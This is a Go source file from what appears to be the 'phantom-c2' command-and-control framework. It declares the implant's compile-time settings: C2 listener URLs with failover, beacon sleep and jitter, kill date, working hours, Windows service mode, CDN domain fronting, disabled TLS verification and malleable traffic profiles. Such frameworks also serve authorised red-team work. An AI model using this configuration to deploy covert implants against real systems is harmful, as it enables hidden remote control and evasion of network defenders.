package implant

// These variables are injected at compile time via -ldflags.
// Example: go build -ldflags "-X 'github.com/phantom-c2/phantom/internal/implant.ListenerURL=https://c2.example.com:443'"
// ListenerURL is a comma-separated list of C2 URLs for failover rotation.
// Example with failover: -X '.../ListenerURL=https://primary:443,https://backup:443'
var (
	Version       = "dev"
	ListenerURL   = "https://127.0.0.1:443"
	SleepSeconds  = "10"
	JitterPercent = "20"
	KillDate      = "" // Optional: YYYY-MM-DD format, agent self-terminates after this date
	WorkingTime   = "" // Optional: "HH:MM-HH:MM" (24h) — agent only beacons within this window
	StagingToken  = "" // Optional: staging token for /api/v1/update authorization
	ServerPubKey  = "" // Base64-encoded RSA public key (embedded at compile time)
	RunAsService  = "" // Set to "true" to run as Windows service
	FrontDomain   = "" // CDN domain for SNI-based domain fronting (e.g., "cdn.microsoft.com")
	HostHeader    = "" // Override HTTP Host header for domain fronting (e.g., "c2.workers.dev")
	TLSInsecure   = "" // Set "true" to disable TLS cert verification (self-signed C2)

	// Malleable profile settings (from the selected Phantom profile)
	RegisterURIs  = "" // Comma-separated register URIs (rotated per request)
	CheckInURIs   = "" // Comma-separated check-in URIs (rotated per request)
	DataTransform = "" // body | cookie | header | uri
	ParamName     = "" // Parameter/cookie/header name for non-body transforms
)
